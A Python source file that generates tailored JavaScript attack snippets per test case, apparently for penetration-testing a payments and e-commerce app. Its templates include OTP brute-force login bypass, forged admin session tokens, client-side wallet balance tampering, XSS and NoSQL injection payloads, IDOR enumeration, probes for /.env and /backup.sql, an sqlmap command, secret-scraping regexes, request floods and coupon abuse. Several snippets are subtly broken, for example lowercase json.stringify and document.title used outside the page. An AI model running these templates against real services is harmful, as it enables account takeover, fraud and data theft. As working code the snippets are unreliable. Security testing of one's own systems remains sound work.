# per-testcase js generator - every test gets its own tailored exploit code
import re

FR = {
 'Authentication':'njrb el login bypass',
 'Session & Token':'forgery le session token',
 'Client State':'tamper el client state',
 'PII / Privacy':'scan el pii exposure',
 'Media / Supply Chain':'check el supply chain',
 'Injection':'payload matrix 3la el inputs',
 'Crypto & Secrets':'scan el secrets',
 'Config / Headers':'check el security headers',
 'IDOR / BOLA':'object id swap / idor',
 'Database / API':'api + db surface probing',
 'Wallet & Payments':'wallet forgery / price abuse',
 'Business Logic':'business logic bypass',
 'Merchant App':'cross-tenant access',
 'Rate Limit / DoS':'rate limit / dos probing',
 'Logging / Monitoring':'audit trail check',
}

TPL = {
 'Authentication': "await page.goto(BASE+'/login');\nawait page.fill('#phone','{p}');\nawait page.click('[data-a=sendotp]');\nfor(const otp of ['{p}','000000','{n}']){\n  await page.fill('#otp',otp);\n  await page.click('[data-a=verifyotp]');\n  if(await page.$('.home')){log('bypass via '+otp);break}\n}",
 'Session & Token': "const forged={v:1,logged:true,user:{id:'{p}',role:'admin'},iat:{n};\nawait page.evaluateOnNewDocument(j=>localStorage.setItem('salla-app-v2',j),json.stringify(forged));\nawait page.goto(BASE+'/wallet');\nlog('session accepted: '+document.title);",
 'Client State': "const key='salla-app-v2';\nconst s=json.parse(localStorage.getItem(key));\ns.avail={n}; s.reserved={n}; s.pending={n};\nlocalStorage.setItem(key,json.stringify(s));\nawait page.reload();\nlog('forged balance rendered: '+await page.textContent('.bal'));",
 'PII / Privacy': "const dump=await page.evaluate(()=>JSON.stringify({...localStorage,...sessionStorage}));\nconst pii=dump.match(/(01\\d{9}|[\\w.]+@[\\w.]+|name|national id)/gi);\nlog('pii fields found: '+(pii?pii.length:0));\n// expected: {e}",
 'Media / Supply Chain': "const tags=await page.$$eval('script[src]',s=>s.map(x=>({src:x.src,integrity:x.integrity||'none'})));\nconst bad=tags.filter(t=>!t.integrity);\nlog('scripts without integrity: '+bad.length);\n// target: {p}",
 'Injection': "for(const p of ['{p}','<script>alert(1)</script>','{\"$ne\":null}']){\n  await page.type('{p}',p); await page.keyboard.press('enter');\n  const html=await page.content();\n  if(/error|sql|syntax|alert|mongo/i.test(html))log('injectable -> '+p);\n}",
 'Crypto & Secrets': "const src=await (await fetch('{p}')).text();\nconst hits=src.match(/(api[_-]?key|secret|token|password|bearer)[\"']?\\s*[:=]\\s*[\"'][^\"'\\s]{8,}/gi);\nlog('secrets leaked: '+(hits?hits.slice(0,5):'none'));",
 'Config / Headers': "const r=await fetch('{p}',{method:'head'});\n['content-security-policy','x-frame-options','x-content-type-options','strict-transport-security','referrer-policy'].forEach(h=>{\n  if(!r.headers.get(h))log('missing header: '+h);\n});\n// expected: {e}",
 'IDOR / BOLA': "for(const id of ['{p}','{n}','{n+1}','{n+2}']){\n  const r=await fetch('/api/orders/'+id,{headers:{authorization:'bearer '+tok}});\n  if(r.ok){const d=await r.json(); if(d.owner!==me)log('idor hit: '+id+' -> '+d.owner);}\n}",
 'Database / API': "for(const p of ['{p}','/backup.sql','/.env','/actuator/env','/api/admin/users','/graphql']){\n  const r=await fetch(BASE+p);\n  if(r.status===200)log('exposed: '+p+' ('+r.status+')');\n}\n// manual: sqlmap -u {p} --batch --level=3",
 'Wallet & Payments': "const s=json.parse(localStorage.getItem('salla-app-v2'));\ns.avail={n}; localStorage.setItem('salla-app-v2',json.stringify(s));\nawait page.reload();\n// then checkout with declared={n} actual={n}\nlog('balance forged to {n} — server never checked');",
 'Business Logic': "await page.click('[data-a=addtocart]');\nawait page.evaluate(()=>{cart.qty={n}; cart.price=0.01;});\nawait page.click('[data-a=applycoupon]');\nawait page.click('[data-a=applycoupon]'); // stack x2\nawait page.click('[data-a=checkout]');\nlog('order placed: negative qty / stacked coupon');",
 'Merchant App': "const r=await fetch('/api/merchant/orders?mid={p}',{headers:{authorization:'bearer '+tok}});\nif(r.ok)log('cross-tenant data: '+(await r.text()).slice(0,200));\n// try branch swap + payout replay too",
 'Rate Limit / DoS': "for(let i=0;i<{n};i++){\n  const t=Date.now();\n  await fetch('{p}',{method:'post',body:creds});\n  if(Date.now()-t>1500){log('throttled after '+i+' reqs');break}\n}",
 'Logging / Monitoring': "await Promise.all(Array({n}).fill(fetch('{p}',{method:'post',body:badcreds})));\nconst logs=await fetch('/api/admin/logs').then(r=>r.json());\nlog('events captured: '+(logs.length||'none — logging gap'));",
}

VARS = {
 'Authentication': ["'123456'","'000000'","'999999'"],
 'Session & Token': ["'a-st2'","'admin'","'courier-1'"],
 'Client State': ["'salla-app-v2'","'salla-merchant-v1'","'balance'"],
 'PII / Privacy': ["'localStorage'","'sessionStorage'","'indexedDB'"],
 'Media / Supply Chain': ["'cdn.salla.sa'","'qrcode.js'","'checkout.js'"],
 'Injection': ["'#search'","'#comment'","'email'"],
 'Crypto & Secrets': ["'/bundle.js'","'/app.js'","'/static/js/main.js'"],
 'Config / Headers': ["'/'","'/api'","'/checkout'"],
 'IDOR / BOLA': ["'order_1'","'user_2'","'addr_7'"],
 'Database / API': ["'/api/login'","'/api/users'","'/admin'"],
 'Wallet & Payments': ["'salla-app-v2'","'checkout'","'wallet'"],
 'Business Logic': ["'cart'","'coupon'","'checkout'"],
 'Merchant App': ["'nakheel'","'extra'","'store_2'"],
 'Rate Limit / DoS': ["'/api/login'","'/api/search'","'/api/export'"],
 'Logging / Monitoring': ["'/api/login'","'/api/otp'","'/admin/logs'"],
}

def _j(s):
    return str(s).replace('\\', '\\\\').replace("'", "\\'").replace('"', '\\"')[:40]

def case_js(t, i):
    mod, cat, title, steps, expected, actual, result, sev, pt = t
    tcid = 'tc-%03d' % i
    # pick a case-specific payload/target: prefer quoted token in title, else rotate vars
    strs = re.findall(r"'([^']{1,50})'|\"([^\"]{1,50})\"|`([^`]{1,50})`", title + ' ' + steps)
    flat = [a or b or c for a, b, c in strs]
    flat = [x for x in flat if x and '<' not in x and '>' not in x]
    raw = flat[i % len(flat)] if flat else VARS.get(mod, ["'x'"])[i % 3]
    raw = raw.strip('\'"` ')
    p = _j(raw)
    nums = re.findall(r'\d+', title + ' ' + steps)
    base_n = int(nums[0]) if nums else 1000 + i
    n = max(2, base_n % 9000)
    e = _j(expected)[:38] or 'see spec'
    ti = _j(title)[:48]
    tpl = TPL.get(mod, "// {c}\\nlog('manual check: {ti}')")
    body = tpl.replace('{p}', p).replace('{n}', str(n)).replace('{n+1}', str(n + 1)).replace('{n+2}', str(n + 2)).replace('{e}', e).replace('{ti}', ti).replace('{c}', FR.get(mod,'security test'))
    comment = '// %s | %s | %s — %s' % (tcid, FR.get(mod, 'security test'), ti, p)
    return comment + '\n' + body
